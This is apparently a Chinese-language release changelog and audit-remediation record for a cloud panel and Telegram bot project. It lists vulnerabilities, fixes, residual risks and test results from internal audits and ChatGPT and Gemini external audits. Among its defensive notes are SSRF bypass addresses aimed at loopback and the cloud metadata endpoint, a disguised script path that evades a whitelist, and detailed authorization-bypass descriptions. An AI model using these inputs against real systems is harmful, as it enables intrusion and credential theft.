- **M-2（中）**：36 个确认点仍未迁移 nonce。修法：按风险排序先迁最危险的 8 个（terminate、delvol、delpubip、delbucket、batchterminate、delbb、delbbsel、delibbsel），发起处调 `register_pending_confirm` 传完整目标，执行走门 2/4（TTL 10 分钟、单次消费）+ M-1 完整目标比对；没选“一次全迁”（剩余多为低危或带额外输入态，全迁一轮的回归面大）。残余：未迁移的 28 个仍可重放，其中 restartbot/upgrade 与 resetpwd/createapikey 风险相对较高，下一轮按同款模式迁移。
- **M-3（中）**：`/command` 在演示模式下完全不受限，且声称记载该边界的文档文件在仓库里不存在。修法：核查发现 `docs/bot-security-boundaries.md` 在本地树里已存在（v2.29.1 本地 Bot 组工作产物，GitHub v2.29.1 head 里没有），三处引用均有效，措辞补强为“演示模式白名单用户仍可经 `/command` 拿到已保存主机的 root shell，演示部署不得把白名单给不可信用户”；未给 `/command` 加 DEMO_MODE 拒绝（产品决策未定）。
- **L-1（低）**：`_profile_is_admin` 在名单/角色表读失败时返回 False，M4 拒绝静默失效。修法：新增 `_profile_admin_status()` 返回 `("admin"|"not_admin"|"unknown", reason)`，读失败时返回 `"unknown"` 并记 error 日志，`set_current_profile` 在 allowlist 未设时遇 unknown 抛错拒绝；仍保持“查不到 API 用户 OCID 时不定性为管理员（不拦）”。
- **L-2（低）**：Reauth 10 分钟窗口不绑定具体 action，三类 L15 删除共用一个标志。**接受现状，未改代码**：文档所述“同类删除”设计而非实现错误；收紧到 (action, target) 绑定会让连续删多个组/策略时反复输密码，可用性代价大于收益。
- **L-3（低）**：`text_input_callback` 无 `@require_allowed`。修法：补装饰器，与其他 handler 对齐（实际不可旁路，`pending_input` 只能由已加白名单的 handler 设定）。
- **L-4（低）**：`handlers_client.py` 的 web.ssh 导入失败兜底写 pending 记录时无 flock、无过期清理。修法：兜底也走同一文件锁 + 读时过期过滤。
- **L-5（低）**：`web/ssh.py` 兜底 `DATA_DIR` 是仓库根 `data/`，与注释不一致。修法：改成与 `web/config.py` 一致的默认路径（`MBOT_WEB_DATA_DIR` 优先、否则 `~/workspace/rbot-clone/web/data`）。
- **L4 遗留（低）**：Bot 进程启动代理校验未覆盖。修法：`tgbot/bot.py` 新增 `check_startup_oci_proxy()`，`main()` 在 `bootstrap()` 后调用，非法代理记 error 并拒绝使用，不阻塞启动。

**仓库泄露 + 安装/脚本/OCI 供应链：**
- **钉死锚点挪到 v2.29.1**：Parent 通过 GitHub 网页 Releases 建好两个 tag（`git ls-remote` 核实：v2.29.0 → 138aac6e、v2.29.1 → 65a64c3c），`install.sh`、`scripts/deploy.sh`、`tgbot/client_ops.py` 三处 `MBOT_PINNED_TAG` v2.29.0→**v2.29.1**、`MBOT_PINNED_COMMIT` 138aac6e→**65a64c3c**，成对改；`client_ops.py` 的过时注释（"no v2.29.0 tag exists"）已更新。验证：干净 clone（v2.29.1/65a64c3c）三路 `verify_pinned_head` 全部通过（仅 GPG 未签名 warning）；tag 被临时移到另一 commit 后三路全部拒绝。GPG 仍保持 warn-only（无签名密钥基础设施，收紧会断掉所有安装/升级）。
- **H-1（高）**：真实 Bark 设备 Key 残留在公开 GitHub 历史中（v2.25.0 引入、v2.26.0 删除）。**只调查，不改历史**：哈希比对确认该 Key 已于 2026-11-29 轮换失效，残留风险低；历史重写（git filter-repo + 强制推送）需协调所有克隆方，且旧 Key 已失效，重写收益低而协调成本与断链风险高，**留给用户定，不执行**。
- **H-2（高）**：`scripts/deploy.sh` 的 `cmd_install` 在安装目录已有 `.git` 时跳过全部钉死校验。修法：else 分支改为 `git fetch origin --tags` → 签出钉死 tag → `verify_pinned_head`，不符 `exit 1`（与 install.sh update_code 同款）；没选“只校验不签出”（现有签出若在别的 commit 上，校验会拒绝、但用户重跑 install 的合理诉求是修回钉死版，签出后校验两者兼得）。
- **M-1（中）**：`deploy.sh cmd_upgrade` pip 失败后服务停在原地，无自动回滚。修法：新增 `restore_backup()` 与 `rollback_after_failure()`，接在 pip 钉死不一致、两次 pip 安装失败、健康检查失败四处，失败即自动从 `$BACKUP_DIR` 恢复并重启旧版；没选“只 `systemctl start` 旧服务”（新代码 + 旧依赖仍可能起不来）或“只提示手动 rollback”（无人值守时服务就停在原地）。
- **M-2（中）**：`install.sh cmd_auto_upgrade` mbot 分支升级前不备份、无回滚。修法：进子 shell 前先 `backup_install_dir`（路径经临时文件传回父 shell，备份失败则跳过本次升级）；pip/健康检查失败时恢复备份，失败 Bark 里附备份路径与手动恢复命令。
- **M-3（中）**：`install.sh` 自带的 `upgrade_nginx()` 绕过了 `nginx-auto-update.sh` 的全部安全措施。修法：优先调用 `$INSTALL_DIR/scripts/nginx-auto-update.sh`（可执行时）；fallback 路径保留旧 apt 流程，但加 `coraza_module_installed()` 门——已装 Coraza 而无候选包时拒绝单独升级，有候选包时 Coraza 包一起升；没选“把逻辑抽成共用函数”（改动面大，两处实现易再漂移；委托保证单点维护）。
- **M-4（中）**：`nginx-auto-update.sh` 的 Coraza“无候选包时只升 nginx”在模块已装时可能把 nginx 弄宕，且回滚也救不回来。修法：决定只升 nginx 前先查模块是否已装，已装而无候选包时记 ERROR、剪备份、`exit 1`，不动 nginx；没选“降级 nginx 二进制”或“卸载 Coraza 模块后升级”（前者需指定旧版本号且源里未必有，后者会静默丢掉 WAF）。
- **M-5（中）**：M13 SSRF DNS 重绑定 TOCTOU 残留——校验与取数是两次独立 DNS 解析。修法：`web/security.py` 新增 `resolve_validated_ips()`（单次 `getaddrinfo`，全部结果校验，任一落禁用段或解析失败抛错）；`tgbot/bark.py` 的 `_open_no_redirect` 改为按校验通过的第一个 IP 字面量建连（`http.client`，`server_hostname`=原域名保 SNI/证书，`Host` 头保留原域名），3xx 抛错不跟随重定向；`oci/client.py` 代理在使用时复核（`_proxy_use_time_ok`，每代理 60 秒缓存）。没选“换 httpx 自定义 transport”（引入新依赖与新 transport 层，改动面大）。
- **M-6（中）**：`check_desensitize.sh --git-history` 的邮箱误报噪声会埋掉真实命中。修法：`EMAIL_RE` 要求本地部分以字母数字开头；`scan_git_history` 先剥行首 diff 标记再匹配。重跑 `--git-history`：恰好 2 处命中（均为 H-1 Bark Key），邮箱噪声 0。
- **M-7（中）**：`vps_security_guard.sh` 的可疑标记仍以前置 `is_known_good_text` 子串匹配为门（已知残留，实测确认分级被压低）。修法：门从“整段文本任一子串命中”改为“逐行判定”——仅当每一行都通过 `is_known_good_line` 才跳过可疑检查，`check_persistence` 与 `check_new_service` 两处都改；没选“只把门改成行首匹配”（行尾注释仍可绕过）或“删掉良性豁免”（自家正常行会误报）。
- **L-1（低）**：`is_known_good_line` 模板不认自家看门狗 cron 行的 `/usr/bin/python3` 写法。修法：模板 `(python3 )?` 改为 `((/usr/bin/)?python3 )?`（改模板才能覆盖已部署机器上的存量 cron 行，比改 `dd_security.sh` 用裸 python3 更彻底）。
- **L-2（低）**：pip 版本一致性运行时检查只在两处有，另四处缺失。修法：四处补齐（`deploy.sh` cmd_upgrade、`install.sh` auto-upgrade 子 shell 与 cmd_upgrade、`client_ops.py` upgrade_client 用 Python 等价实现）。
- **L-3（低）**：机器人手动升级提示词跳过了 pip 钉死与 commit 校验。修法：提示词补上先装 `requirements-pip.lock`、签出后 `git rev-parse HEAD` 与钉死 commit 核对两步。
- **L-4（低）**：`install.sh cmd_upgrade` 健康检查失败仍打印“升级完成”。修法：失败时 warn（附备份路径与手动恢复命令）+ 返回非零，不打印 ok。
- **L-5（低）**：`nginx-auto-update.sh` 的几处小毛病。修法：失败分支也调 `prune_backups`；备份/恢复 `cp -r`→`cp -a`；`apt-get update` 失败记 ERROR 行并 `exit 1`；`rollback_nginx` 回滚后重启失败返回 1。
- **L-6（低）**：元字符剥离放过 `2>>`。修法：剥离时先把 `2>>` 折成 `2>` 再剥 `>>`/`2>&1`，残留 `>` 即被拒。

### ChatGPT 外部审计第 1 批（L15，审 GitHub v2.29.0）
- **group_name 伪造绕过（高）——已修，不用再做**：ChatGPT 审的是 v2.29.0，报的是 F1 的原样；v2.29.1 已修（按 group_id 向 OCI 查真实组名），这项只证明 ChatGPT 的审计是准的、也证明 F1 的修补有必要。
- **`is_last_admin` / `delete_group` 的 `or []` fail-open（高，新增）**：本地 v2.29.1 的 `oci/iam.py:198` 与 `:560` 都有 `members = cli.sdk_list_group_users(...) or []`。SDK 返回 None 时被转成 `[]`，后面的 `isinstance(members, list)` 检查成了死代码：`is_last_admin` 返回 False 放行删除；`delete_group` 认为组为空继续删。修法：去掉 `or []`，None/非列表一律抛 `RuntimeError` 拒绝；只有 OCI 明确返回空列表才认定无成员；两处都要改。补 Mock 测试（None → 拒绝、字典 → 拒绝、异常 → 拒绝、空列表 → 正常、单成员 → 最后管理员）。
- **自己移出 Administrators 的保护依赖 `caller_ocid` 显式传入（中，新增）**：`remove_user_from_group` 里 `if caller_ocid and user_id == caller_ocid:`，`caller_ocid` 为 None 时自己移出检查直接跳过。修法：在核心函数内统一解析真实调用者 OCID（显式 `caller_ocid` 优先，否则 `get_profile_user_id(profile)`）；仍解析不出时，对 Administrators 组移除直接抛错拒绝；Web/Bot/直接调用走同一保护。没选“仅在 `caller_ocid is None` 时拒绝所有移组”（会误伤非管理员组的合法调用）或“改所有调用方强制传参”（直接调用核心函数的第三方仍会漏传，防线应落在核心层）。

### ChatGPT 外部审计第 2 批（RBAC + demo，审 GitHub v2.29.0）
- **P2（中）受保护名单 `ocids` 字段类型未校验**：本地 `oci/protected_admins.py:234` 的 `raw = data.get("ocids") or []`。ocids 是字符串时 `for item in raw` 逐字符遍历，非法条目只记 warning 忽略，最终返回空集 + `LIST_STATUS_PRESENT`；bootstrap 开关为 1 时允许 bootstrap → 调用方解析为 super_admin。修法：dict 形式要求 `"ocids"` 存在且为 list，否则 `LIST_STATUS_CORRUPT`；任一非法 OCID 条目即整文件判 CORRUPT（不静默忽略）；bootstrap 只允许“文件缺失”或“格式完全合法且 `ocids: []`”。没选“非法条目静默跳过但非空时才判 PRESENT”（仍让类型错误的文件产出空名单，与 fail-closed 设计相悖）。
- **`resolve_data_profile()` 接口风险核查**：AST 扫描 `oci/`、`web/`、`tgbot/`、`mcp_server.py`，生产调用方仅一处（`web/routes/iam.py:243`，以 `set(config.PROFILES)` 传 `configured_profiles`）；`configured_profiles=None` 且无 allowlist 时默认放行的分支在生产上不可达。选了“核查 + 回归测试（AST 扫描断言所有调用点都传参），不改默认值”——默认放行可能是其他合法调用的兜底，贸然收紧会误伤未发现的调用方。
- 其余核实干净，不用修：服务端绑定调用方身份（MCP 路径已证实不能冒用）、角色表缺失/损坏 fail-closed、bind-domain 演示双重拦截、MCP 6 工具全只读——与我方审计结论一致。

### ChatGPT 外部审计第 3 批（IPv6 开关 + SSH/SFTP，审 GitHub v2.29.0）
- **P3（低）串行控制台内层 Transport 未校验网关主机密钥**：`web/ssh.py` 的 `connect_console` 内层用裸 paramiko.Transport 连 OCI 控制台端点，再开 direct-tcpip 通道；内层没有加载 known_hosts、没有指纹校验。修法：新增 `_verify_console_gateway_key()`，`proxy.start_client()` 后、`auth_publickey()` 前取 `get_remote_server_key()` 与 known_hosts 中 `[host]:443` 的记录比对；匹配放行；已存但不同 → 记 pending + 抛 `HostKeyChangedError`；无记录/known_hosts 不可读 → 记 pending + 抛 `UnknownHostKeyError`；失败时经已有 except 块关闭 proxy，绝不向未验证网关发认证。没选“自动信任首次网关密钥（TOFU 静默）”（静默信任等于没验）或“把网关指纹写死进配置”（区域端点密钥会轮换，写死会频繁误拦）。
- **P3（低）`known_hosts` 读取失败按空文件处理，可能覆盖原有信任记录**：`web/ssh.py` 的 `_write_known_host` 里 `except OSError: existing = []`，之后仍 os.replace 原子写盘。修法：读取失败（含解码错误）直接抛 `OSError` 禁止覆盖；只有文件不存在才从空列表开始。
- **小加固**：`_detect_sysctl()` 只接受 `"/sbin/sysctl"` 或 `"sysctl"`，其他路径、带参、多行输出一律返回 `None` 走 `/proc` 兜底。
- 干净的部分，不用修：IPv6 开关无注入（命令模板固定值）、普通 SSH 首次连接不是自动信任、SFTP 无直接路径穿越、新建 SSH/SFTP 会话已绑创建者；SFTP 的 TOCTOU 残余竞态是已知残余。

### ChatGPT 外部审计第 4a 批（install.sh 前半，审 GitHub v2.29.0）
- **P1（MBOT_PINNED_COMMIT 为空 + GPG 只警告）——在本地树里已不存在，不用再修**：本地三处已是 v2.29.1/65a64c3c，GitHub 上两个 tag 也已存在且指向正确；ChatGPT 审的是 v2.29.0 源码，看到的是旧状态。GPG 仍保持 warn-only，不要收紧。
- **lego 二进制哈希记录写入 `|| true` 静默吞错（已修）**：`install.sh` 的 `install_lego()` 记录步骤改为 `_lego_record_ok` 跟踪，任一步失败明确 warn（点名记录文件），仍返回 0。核查确认失败时不会留下不完整/不可信状态：二进制本身已验过 tarball SHA256、装好的 lego 可用；记录缺失或为空时下次运行会重新下载校验安装（fail-safe）。没选“失败即返回 1 降级到自签证书”（记录只是下次重验的缓存，降级证书是过度惩罚）。
- **pip 自身“固定版本但无哈希校验”——已覆盖，不用动**：`requirements-pip.lock` 钉 `pip==26.3` 并附两条官方 PyPI SHA256，`install.sh:605`（及 deploy.sh、client_ops）用 `--require-hashes` 安装。
- 其余核实干净：lego 压缩包 SHA256 + 二进制复验完整、nginx 密钥指纹核对、依赖 lock + `--require-hashes`、无 curl|bash。

### ChatGPT 外部审计第 4b 批（install.sh 后半 + deploy.sh + DD + CF/DNS，审 GitHub v2.29.0）
- **P1（deploy.sh 钉死不完整）——已不存在，不用修**：与 4a 批同根，本地已移好 v2.29.1/65a64c3c；GPG 仍 warn-only。
- **P2（deploy.sh 升级切换不是整体原子）——部分已修，残余记为已知项**：pip/健康检查失败已接 `rollback_after_failure`（M-1），“失败只提示手动 rollback”在当前树里已不成立。残余结构性问题：切换本身是逐条目 `rm -rf` + `mv`，进程被杀/断电正好卡在循环中间时，线上目录新旧混杂，且没人来触发回滚。**本轮选 (b)：记为已知残余，不做 (a)**——(a) 版本目录 + `current` 软链 + 原子 rename 是布局重设计（版本化发布目录、venv/env/端口/数据落点、systemd 单元路径全都假设 `INSTALL_DIR` 就是 live 树），改动大且无升级/回滚/健康检查全路径回归测试 harness 兜底，回归风险高；(b) deploy.sh 由管理员交互执行，中断属于操作/机器故障而非常态，窗口是同一文件系统上每条目毫秒级，现实可触发的失败（pip/健康检查）已自动回滚，备份在手可手动 rollback。
- **DNS 角色级授权待确认——已核查，无代码改动**：`web/routes/dns.py` 各路由只有 `Depends(get_current_user)`，无角色判断；但没有只读面板身份可供拦截：面板登录只认 `admin`（密码哈希）与演示模式的 `demo`/`demo`；`demo` 已被全局演示中间件拦在全部 `/api/dns` 之外（读与写都 403）；`readonly`/`iam_admin` 等是 OCI API 用户的角色，与不走 OCI、只用 Cloudflare 凭据的 DNS 路径无关；用默认 OCI profile 的角色去 gate DNS 会直接弄坏生产（面板跑在低权 `api_user` 上）。DNS 与 bark/gfw/hosts/settings 等面板全局路由一致：登录即管理边界。补角色门禁需要先有一个面板级角色体系，造一个只为 DNS 服务的角色字段是削足适履。
- **小项：lego 原始输出日志权限与脱敏（已修）**：新增 `scrub_lego_log()`——用 python 从 `$LEGO_DIR/env` 里读 `CF_DNS_API_TOKEN`/`CF_API_KEY` 的确切值（不走 argv、不进进程列表），把日志里的出现处替换为 `[REDACTED]`，随后 `chmod 600`；python3 缺失时只 chmod；成功与失败两条路径都调 scrub。
- 干净的部分：DD 无 `--no-check-certificate`、InstallNET 固定 SHA256、CF 凭据无主动写日志、DNS 无匿名入口。

### ChatGPT 外部审计第 5 批（运维脚本 + 认证/SSRF，审 GitHub v2.29.0）
- **P2（中）SSRF 黑名单漏 IPv4-mapped IPv6**：本地实测确认，`http://[::ffff:127.0.0.1]/`、`http://[::ffff:10.0.0.1]/`、`http://[::ffff:169.254.169.254]/` 全部返回未拦截，而明文 127.0.0.1 与 ::1 均被拦。修法：`web/security.py:_ip_is_blocked` 开头用 `ipv4_mapped` 把 `::ffff:<IPv4>` 解回 IPv4 再走黑名单；`tgbot/bark.py` 的两处内联兜底同款处理。没选“在黑名单里加 `::ffff:0:0/96` 等映射网段”（要逐段枚举且 DNS 返回的映射地址仍可能漏；入口解包后字面量、DNS 解析、`is_blocked_private_host`、`resolve_validated_ips` 四条路径一次全修）。
- **P2（中）安全守护基线模板可被伪装脚本名绕过**：`scripts/vps_security_guard.sh:247、:249` 的模板在脚本名前用了 `[^[:space:]]*` 前缀，`/usr/local/bin/evil-vps_security_guard.sh` 这类带任意前缀的名字也能匹配白名单后缀；v2.29.1 只修了同一处的行尾注入，没修这处前缀。修法：白名单改精确绝对路径锚定（不允许任意前缀/后缀），自动采纳前核验目标文件存在且是常规文件（非符号链接）；不能证明可信时只报警、不更新基线。利用仍需 root 写 cron + 写脚本文件的权限（与 Gemini 那项同理），但修法成本低，值得做。
- **P2（中）图形验证码无全局上限、无过期清理**：`web/captcha.py:133-220`、`web/routes/auth.py:211-230`，`CaptchaStore.create()` 只插不封顶、过期记录只在 verify() 时删、captcha_rate 也无清理；验证码默认关闭（`MBOT_CAPTCHA_ENABLED=1` 才开），风险有条件。修法：`CAPTCHA_MAX_STORED = 1000`；`create()` 先批量删过期、再计数，仍满抛 `CaptchaStoreFullError`；`CaptchaRateLimiter.check()` 每次顺带批量删已过窗口的记录；两类各加 `cleanup_expired()`；取码接口存满时返回 503（不是 500）。没选“后台定时任务清理”（面板无常驻清理任务，借每次操作顺带清理零新增调度）。
- **Bark URL 校验下沉到 `save_bark_config()`（已修）**：Bark 新 URL 路由层 fail-closed 已确认，但只提交 Key / toggle / generate-key 时不重新校验已有 URL。修法：`tgbot/bark.py` 新增 `_validate_bark_url()`，`save_bark_config()` 保存前校验最终 URL、非法抛 `ValueError` 拒绝落盘；Web 三路与 Bot 四路全部接住 `ValueError` 返回 400/回复用户。没选“给每个入口各补一份校验”（七个入口各写一份迟早漂移，保存层是唯一汇合点）。
- **nginx-auto-update 只查 libnginx-mod-http-coraza 的候选、没单独查 libcoraza1（已修）**：改成两个包都查（`CORAZA_MISSING` 列出缺失包名）；缺任一时明确区分——模块已装 → ERROR“拒绝单独升级 nginx”+ `exit 1`（跳过升级）；模块未装 → WARNING“允许只升级 nginx”并点名缺失包；升级后核查：模块已装或本次同步升级了 Coraza 时，`nginx -T` 必须还能看到 `load_module …coraza`，否则回滚 + `exit 1`。没选“缺任一包一律中止”（未装模块的机器如 Ubuntu noble 根本无 Coraza 包，一律中止会让 nginx 永远升不上去）。
- 确认不用修的两点：nginx Coraza 缺包回退有明确 WARNING、不是静默失败（与 Gemini 结论一致）；登录锁定双维度（用户名+IP、5 次、1→30 分钟封顶）设计合理无绕过。

### 哨兵黑盒侦察 bot.136137.xyz（2026-11-30 06:17）
- **X-Frame-Options 同时有 DENY 与 SAMEORIGIN、nosniff 重复（已修）**：根因是应用层与 nginx 模板各加一次，响应里出现 DENY + SAMEORIGIN 冲突值与重复 nosniff（Referrer-Policy 也重复，一并收敛）。修法：`install.sh` 的 `NGINX_SECURITY_HEADERS` 删掉 `X-Frame-Options` / `X-Content-Type-Options` / `Referrer-Policy` 三行，只保留 HSTS 与 Permissions-Policy；应用层（`web/app.py:_security_headers`）继续独家负责这三项（DENY + nosniff + no-referrer）。没选“nginx 独家、应用层去掉”（面板可直连 9527 访问，去掉应用层会让直连访问丢头）。**注意：.160 生产 nginx 仍带旧三行**——本地只改了 install.sh 模板，部署时须同步删掉 .160 live vhost 里的这三行（或重跑 install.sh 的 nginx 段）。
- **CSP 的 `script-src` 含 `'unsafe-inline'`（已修，去掉了）**：核查确认全站只有 5 处内联 `<script>`（base.html：主题初始化、Clarity、Matomo；login.html：Clarity、Matomo），无内联事件处理器、无 `javascript:`、无 `eval`。修法：全部外联（新建 `web/static/js/theme-init.js`、`clarity-loader.js`、`matomo-loader.js`，服务端值改走 script 标签的 `data-*` 属性传入）；`web/app.py` 的 CSP `script-src` 去掉 `'unsafe-inline'`。没选“改用 nonce”（nonce 需每响应生成并注入模板，改动面比外联大，且外联后静态文件可缓存）。残余：`style-src` 仍有 `'unsafe-inline'`（页面大量行内 style 属性，收紧需前端重构，不在本批）。
- **robots.txt 404（已修）**：`web/app.py` 加 `GET /robots.txt`：`User-agent: *\nDisallow: /\n`，不写任何路径，不暴露接口前缀。
- **favicon.ico 404（已修）**：新建 `web/static/favicon.png`（32×32，蓝底白 M，与顶栏 logo-mark 同款）；`web/app.py` 加 `GET /favicon.ico` 返回该文件；base.html 与 login.html 的 `<head>` 加 `<link rel="icon">`。

### 未改 / 接受现状（已写入本版记录）
- GPG 仍为 warn-only（无签名 tag、无密钥基础设施，收紧会让所有安装/升级失败；密钥由谁持有、公钥如何分发，等用户定）。
- deploy.sh 升级切换的逐条目 mv 中断窗口记为已知残余（选了 (b)，见 4b 批 P2）。
- M-2 仍有 28 个确认点未迁移 nonce（start/stop/restart、changeip、resize、reinstall、restorebb、bootswap、deloldestbb、delipv6、delobj、delplan、delmfa、建用户/密钥类、改用户描述/邮箱、batchstart/stop/restart、createsender、openport、restartsvc、restartbot、upgrade、rename），其中 restartbot/upgrade 与 resetpwd/createapikey 风险相对较高，下一轮按同款模式迁移。
- L-2：二次认证 10 分钟内同类删除共用，接受现状不收紧。
- `/command` 未加 DEMO_MODE 拒绝（产品决策未定）；`docs/bot-security-boundaries.md` 已补并写明边界。
- `style-src` 仍含 `'unsafe-inline'`（行内 style 属性多，收紧需前端重构）。
- `resolve_data_profile` 默认放行分支仍在（已有 AST 回归测试锁住现有调用点，未来新增调用方忘传参会被测试拦住）。
- H-1 公开历史中的 Bark 设备 Key 已轮换失效，历史重写（git filter-repo + 强制推送）留待用户决定。
- M13 残留：Bark 侧解析钉死已落地；OCI 代理使用时复核有 60 秒缓存窗口（窗口内 DNS 翻转理论上仍可能）。
- L6（Bot 在创建时把 root 密码明文发一次到 Telegram 私聊）仍是产品设计选择，只改了措辞，未改行为。
- zjg.136137.xyz 的 HSTS max-age=0 未在本轮查（根因待查，另行分派）。

### 任务管理页修复（用户上报，推送前发现）
- **任务管理页加载失败（已修）**：任务列表非空时渲染报 `t is not a function`，整个任务管理页加载失败。根因是 `web/static/js/tasks.js` 的 `render()` 里 `tasks.map(function (t) {...})` 的回调参数 `t` 遮住了外层的翻译函数 `t()`，行里调 `t("common.cancel")` / `t("tasks.delete")` 时把任务对象当函数调。修法：回调参数改名 `task`，相关属性访问同步改名；空列表时走不到这段，所以之前看着正常。

### 测试
- 新增 189 个测试：Web + IAM 核心组 87 个（`tests/test_audit_20261130_group_web_iam_2292.py`）、供应链组 57 个（`tests/test_audit_20261130_supply_chain_2292.py`）、Bot 组 45 个（`tests/test_audit_20261130_group_bot_2292.py`）。
- .160 测试副本全量：Ran 4374 tests，OK（日志 `/tmp/full-run-2292c.log`；4372 + 2 = 4374）。
- 全量失败修复（发布后补修，未改版本号）：首轮全量 27 失败（4 FAIL + 23 ERROR）已全修——根因是审计测试在进程内 `importlib.reload` 重载共享模块（新建类对象，致其他模块 `from ... import` 的旧类失效），L-4/L-5 改为子进程隔离验证并加 L-6 防重载哨兵；Bark 重定向测试改测新 `_open_no_redirect`；主题测试改测外联 `theme-init.js`；loopback 测试补 `DATA_DIR` 隔离（防待确认指纹残留触发脱敏扫描）。修复时新增 2 个测试（Bark 200 直通、L-6 哨兵），故总数 4372 → 4374。

## [2.29.1] - 2026-11-30

本版是纯修补版（修订号 +1，无新功能）：第七份审计（基于 GitHub v2.29.0，head 138aac6e）与第 6 轮外部审计（用户贴回）的发现修补，另含 H-01 钉死锚点修补、一项补推（Bot 端死 DEFAULT）与 Gemini 外部审计第 5 批的 2 项低危。

### 第七份审计发现与修补（基于 GitHub v2.29.0，head 138aac6e）
审计分三组进行（Web 面板、Telegram 机器人 + 配置/密钥存储、仓库泄露 + 安装/脚本/OCI 供应链），另复核上一轮残留 L7/M12/M13 与 v2.29.0 各修补的回归。核实通过、无需改动的有：L7（SameSite=lax 兜底成立，维持现状）、M13（SSRF 修补到位，无新增漏校验调用点）、A2/A3/A4 回归通过、v2.28.0 抽查（H1/H2/H3/H5/H6、M1/M2/M9/M10/M11/M14/M16）均仍在；第 6 轮外部审计与 Gemini 第 1 批独立复核 L15 干净（0 严重/高/中危），与我方结论一致。
- **F1（高）**：调用方谎报 `group_name` 即可绕过 Administrators 组限制。`oci/iam.py::_resolve_group_name` 传入名非空时直接返回、不按 `group_id` 向 OCI 核对，加组/移出组授权与最后管理员、“不能移出自己”检查一并失效；标准低权 profile 因缺 `use groups` 会在 OCI 侧被挡，但管理员 profile 登记为 `iam_admin` 的配置下可完整利用，且测试无不匹配用例覆盖。修法：tenancy_id 可用时一律按 group_id 向 OCI 查真实组名，传入名仅作比对、不一致直接拒绝；路由层忽略请求传的 group_name、只传 group_id；补谎报拒绝的回归测试（核心层与路由层）。
- **H1（高，补推）**：Bot 端死 DEFAULT 修补声称已修、实际没上 GitHub。核实：GitHub v2.29.0 的 `tgbot/config.py` 里 `effective_default_profile` 0 命中，提交 bc47216 的改动清单里没有 `tgbot/config.py`，只有 CHANGELOG 写着“本版随 2.29.0 发出”；本地树、staging 与 .160 生产都有该修补，推送清单漏了它。**更正 2.29.0 更新日志的说法**：该修补实际随本版（2.29.1）才到 GitHub。本版补推该文件 + 补 Bot 侧回归测试（无凭据时 DEFAULT 不进列表、空账号保留占位、默认回落）。
- **H2（高）**：Bot 的账号表只读进程环境变量，Web 删账号后 bot 重启前仍能看到已删账号（且 H1 的无条件合成会把 DEFAULT 以占位符形态加回来）。修法：tgbot 改以 env 文件为准读 `MBOT_COMPARTMENT_*`（与 web 同款），`set_current_profile` 按磁盘最新状态重算校验、占位符拒绝切换；新增 `reload_profiles()`。
- **M1（中）**：L15 删除确认无 nonce、无单次消费、无 TTL——旧确认消息 + 列表刷新后下标漂移可能删错目标（删组/删 Policy 不可逆）。修法：新模块 `tgbot/confirm.py`，确认 callback_data 带目标 OCID 尾码，执行时校验 + 10 分钟 TTL + 单次消费；已迁移删组、删 Policy、移出组、删用户、删 API Key；未迁移的确认点列在 `UNMIGRATED_CONFIRM_ACTIONS` 里。
- **M2（中）**：Bot 端无 reauth（二次认证），Web 的 L15 删除都要 `require_recent_auth`，Bot 只要白名单 + 当时角色。修法：Bot 端 L15 三类删除在确认后、执行前要求回复面板管理员密码（复用 `web.auth.verify_password`），通过后 10 分钟内同类删除不再要求；3 次输错或超时取消；哈希未配置时直接拒绝。
- **M3（中）**：Host-key 待确认记录跨进程不可见（bot 与 web 各自一份进程内 dict，bot 记的记录没有任何消费方）。修法：待确认记录落盘共享（`DATA_DIR/pending_host_keys.json`，0600，flock 保护，10 分钟 TTL），bot 与 web 共用读写；兜底策略也补上记录调用。
- **M4（中）**：Telegram 白名单是单层权限，切管理员 profile 默认不校验角色。修法：未设 `MBOT_IAM_PROFILE_ALLOWLIST` 时，切到 API 用户在受保护名单里或角色为 super_admin 的 profile 一律拒绝并明说需在 allowlist 里放行；切低权 profile 不变。边界已写入 `docs/bot-security-boundaries.md`。
- **F2（中）**：角色表文件损坏时 `set_role`/`remove_role` 静默清空全表（`load_roles` 不区分不存在与损坏）。修法：照受保护名单的状态感知加载模式新增 `load_roles_with_status()`，文件存在但损坏时拒绝写盘并报 400；`GET /api/iam/roles` 损坏时返回 500 明确错误而非空表。
- **供应链 M1（中）**：pip 自身未被哈希钉死，且三条升级路径根本不钉 pip（`pip==26.3` 无哈希安装；升级路径的 pip 版本随 venv 内旧 pip 漂移）。修法：新文件 `requirements-pip.lock`（pip==26.3 带 wheel + sdist 双哈希，经 PyPI JSON 取值并逐个下载核对）；四处升级路径统一先装 pip lockfile 再装依赖 lockfile；`tgbot/client_ops.py` 新增 `PINNED_PIP` 常量。
- **供应链 M2（中）**：lego 续期脚本从不重验二进制哈希（M12 链条在安装后即断开，安装后被替换的 lego 每 2 天以 root 身份带着 CF 凭据跑一次）。修法：续期脚本在 `exec lego` 前先 `sha256sum` 比对 `.lego.sha256`，缺失或不符时写日志告警并退出、不执行可疑二进制（fail-closed）。
- **供应链 M3（中）**：nginx 自动升级有备份但无回滚（`nginx -t` 或重启失败直接退出，备份只是躺在磁盘上的人工恢复材料）。修法：新增 `rollback_nginx()`（任一步失败恢复备份并重启旧版、写日志）、重启后 curl 健康检查、备份只留最近 5 份、版本比较先去 epoch。
- **F3（低）**：`POST /api/iam/roles/set` 只捕获 `ValueError`，`save_roles` 的 `OSError` 会穿透成未处理 500；审计日志的 `old_role` 在损坏文件时失真。修法：路由补 `except OSError` 返回 500 友好错误，`old_role` 改用状态感知加载的结果。
- **F4（低）**：`DELETE /api/iam/groups/{id}` 与 `DELETE /api/iam/policies/{id}` 检查与删除之间无锁。修法：删组与删 Policy 复用 `_DELETE_USER_LOCK`；已核实 OCI 服务端本身拒绝删除非空组（官方文档 "The group must be empty."），检查是纵深防御。
- **F5（低）**：最后管理员检查仍有跨 worker/进程竞态（`_DELETE_USER_LOCK` 只是进程内线程锁）。修法：改为跨进程锁（进程内线程锁 + `fcntl.flock`，锁文件 `DATA_DIR/iam_delete.lock` 0600 永久保留），拿不到锁时抛错 fail-closed。
- **Bot L1（低）**：签名密钥两套实现共用同一文件，再生时可能互相覆盖；Web 写失败退回进程内临时密钥。修法：Web 侧真正从 `tgbot.task_store` import 签名函数，删本地实现；再生加文件锁；写失败抛错。
- **Bot L2（低）**：受保护名单与角色表的默认路径不跟 `MBOT_WEB_DATA_DIR` 走。修法：两处默认路径优先取 `web.config.DATA_DIR`，读不到回退项目根 `web/data`。
- **Bot L3（低）**：`tgbot/handlers_menu.py` 的 PBKDF2 注释过期（写 100000 次，实际 600000 次）。修法：注释改为 600000 次。
